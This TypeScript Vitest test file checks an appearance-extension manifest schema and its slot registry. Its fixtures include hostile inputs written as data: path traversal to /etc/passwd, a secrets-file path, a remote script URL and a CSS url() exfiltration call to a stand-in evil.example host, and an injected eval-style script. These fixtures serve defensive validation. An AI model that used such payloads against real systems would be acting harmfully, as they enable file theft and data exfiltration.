import { describe, it, expect } from 'vitest';
import { readFileSync } from 'node:fs';
import { resolve, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { execFileSync } from 'node:child_process';

const __dirname = dirname(fileURLToPath(import.meta.url));
const ROOT = resolve(__dirname, '../../../..');

/**
 * Lightweight strict JSON Schema Draft 2020-12 validator for the generated
 * appearance-manifest.schema.json (supports type, required, additionalProperties,
 * pattern, enum, minimum, maximum, minLength, maxLength, minItems, maxItems,
 * properties, items).
 */
function validateAgainstSchema(schema: any, data: any, path = '$'): string[] {
  const errors: string[] = [];
  if (!schema || typeof schema !== 'object') return errors;

  if (schema.type) {
    if (schema.type === 'object' && (typeof data !== 'object' || data === null || Array.isArray(data))) {
      return [`${path}: expected object`];
    }
    if (schema.type === 'array' && !Array.isArray(data)) {
      return [`${path}: expected array`];
    }
    if (schema.type === 'string' && typeof data !== 'string') {
      return [`${path}: expected string`];
    }
    if (schema.type === 'number' && (typeof data !== 'number' || Number.isNaN(data))) {
      return [`${path}: expected number`];
    }
    if (schema.type === 'integer' && (typeof data !== 'number' || !Number.isInteger(data))) {
      return [`${path}: expected integer`];
    }
    if (schema.type === 'boolean' && typeof data !== 'boolean') {
      return [`${path}: expected boolean`];
    }
  }

  if (schema.enum && !schema.enum.includes(data)) {
    errors.push(`${path}: value ${JSON.stringify(data)} not in enum ${JSON.stringify(schema.enum)}`);
  }

  if (typeof data === 'string') {
    if (schema.minLength !== undefined && data.length < schema.minLength) {
      errors.push(`${path}: length < ${schema.minLength}`);
    }
    if (schema.maxLength !== undefined && data.length > schema.maxLength) {
      errors.push(`${path}: length > ${schema.maxLength}`);
    }
    if (schema.pattern && !new RegExp(schema.pattern, 'i').test(data)) {
      errors.push(`${path}: does not match pattern ${schema.pattern}`);
    }
  }

  if (typeof data === 'number') {
    if (schema.minimum !== undefined && data < schema.minimum) {
      errors.push(`${path}: ${data} < minimum ${schema.minimum}`);
    }
    if (schema.maximum !== undefined && data > schema.maximum) {
      errors.push(`${path}: ${data} > maximum ${schema.maximum}`);
    }
    if (schema.exclusiveMinimum !== undefined && data <= schema.exclusiveMinimum) {
      errors.push(`${path}: ${data} <= exclusiveMinimum ${schema.exclusiveMinimum}`);
    }
  }

  if (Array.isArray(data)) {
    if (schema.minItems !== undefined && data.length < schema.minItems) {
      errors.push(`${path}: array length < ${schema.minItems}`);
    }
    if (schema.maxItems !== undefined && data.length > schema.maxItems) {
      errors.push(`${path}: array length > ${schema.maxItems}`);
    }
    if (schema.items) {
      data.forEach((item, i) => {
        errors.push(...validateAgainstSchema(schema.items, item, `${path}[${i}]`));
      });
    }
  }

  if (typeof data === 'object' && data !== null && !Array.isArray(data)) {
    const props = schema.properties || {};
    if (Array.isArray(schema.required)) {
      for (const req of schema.required) {
        if (!(req in data)) {
          errors.push(`${path}: missing required property "${req}"`);
        }
      }
    }
    for (const [k, v] of Object.entries(data)) {
      if (k in props) {
        errors.push(...validateAgainstSchema(props[k], v, `${path}.${k}`));
      } else if (schema.additionalProperties === false) {
        errors.push(`${path}: unexpected property "${k}"`);
      }
    }
  }

  return errors;
}

const VALID_BASE_MANIFEST = {
  id: 'time-warp',
  name: 'Time Warp',
  version: '1.0.0',
  contractVersion: 1,
  resolution: 0.5,
  overlay: { page: 92, travelling: 72, side: 95 },
  palette: { light: ['#F7F7FA', '#3548C8'], dark: ['#0A0A13', '#98A8FF'] },
  files: { shader: 'scene.frag' },
  declaredBytes: { manifest: 1024, shader: 8192, strand: 0, total: 12000 },
  ornaments: {
    'asof-mark': { background: '#3548C8', 'border-radius': '999px' },
  },
};

describe('WP-19.3a Appearance Extension Framework Spec & Schema (V138, K178)', () => {
  it('K178(a): generator --check passes with zero drift and slot registry covers every reference slot with owner platform|pack', () => {
    const out = execFileSync('node', ['scripts/generate-appearance-contract.mjs', '--check'], {
      cwd: ROOT,
      encoding: 'utf8',
    });
    expect(out).toContain('in sync');

    const contract = JSON.parse(readFileSync(resolve(ROOT, 'docs/design/contract/extension-slots.json'), 'utf8'));
    const byId = new Map<string, any>(contract.slots.map((s: any) => [s.id, s]));

    // Every customizable slot from reference
    for (const id of ['background-scene', 'timeline-strand', 'asof-mark', 'choice-trace']) {
      expect(byId.get(id)?.owner, `${id} must be pack-owned`).toBe('pack');
    }
    // Key platform-owned fixed slots
    for (const id of [
      'layout-and-sheets',
      'panel-toggles-and-geometry',
      'timeline-titles-and-interaction',
      'time-banner',
      'core-components',
      'header-footer-typography',
      'travel-date-and-blur',
      'nothing-after-chosen-month',
      'animation-run-policy',
      'wcag-contrast-and-pause',
    ]) {
      expect(byId.get(id)?.owner, `${id} must be platform-owned`).toBe('platform');
    }
  });

  it('K178(b): generated manifest JSON Schema accepts valid manifest and rejects all 10 malicious fixtures (counts > 0)', () => {
    const schema = JSON.parse(readFileSync(resolve(ROOT, 'docs/design/contract/appearance-manifest.schema.json'), 'utf8'));

    // Valid manifest must pass with 0 errors
    expect(validateAgainstSchema(schema, VALID_BASE_MANIFEST)).toEqual([]);

    // 10 malicious manifest fixtures — every single one MUST be rejected
    const maliciousFixtures: Array<{ name: string; manifest: any }> = [
      {
        name: '1. Path traversal ../ in shader path',
        manifest: { ...VALID_BASE_MANIFEST, files: { shader: '../../etc/passwd' } },
      },
      {
        name: '2. Remote URL in strand path',
        manifest: { ...VALID_BASE_MANIFEST, files: { strand: 'https://evil.example/strand.js' } },
      },
      {
        name: '3. Absolute path in shader file',
        manifest: { ...VALID_BASE_MANIFEST, files: { shader: '/var/secrets/key.frag' } },
      },
      {
        name: '4. CSS url() exfiltration in ornament',
        manifest: { ...VALID_BASE_MANIFEST, ornaments: { 'asof-mark': { background: 'url(https://evil.example/leak)' } } },
      },
      {
        name: '5. Disallowed CSS property in ornament (position: fixed)',
        manifest: { ...VALID_BASE_MANIFEST, ornaments: { 'choice-trace': { position: 'fixed' } } },
      },
      {
        name: '6. Resolution exceeding 0.5 cap',
        manifest: { ...VALID_BASE_MANIFEST, resolution: 1.0 },
      },
      {
        name: '7. Overlay below 30% floor (unreadable text)',
        manifest: { ...VALID_BASE_MANIFEST, overlay: { page: 10, travelling: 50, side: 90 } },
      },
      {
        name: '8. Oversized pack (> 256 KB)',
        manifest: { ...VALID_BASE_MANIFEST, declaredBytes: { manifest: 1024, shader: 50000, total: 999999 } },
      },
      {
        name: '9. Unsupported contract version (v99)',
        manifest: { ...VALID_BASE_MANIFEST, contractVersion: 99 },
      },
      {
        name: '10. Unknown top-level injection property (evalScript)',
        manifest: { ...VALID_BASE_MANIFEST, evalScript: 'new Function("alert(1)")()' },
      },
    ];

    let rejectedCount = 0;
    for (const fixture of maliciousFixtures) {
      const errs = validateAgainstSchema(schema, fixture.manifest);
      expect(errs.length, `Malicious fixture "${fixture.name}" must be rejected`).toBeGreaterThan(0);
      rejectedCount++;
    }
    expect(rejectedCount).toBe(10);
  });
});
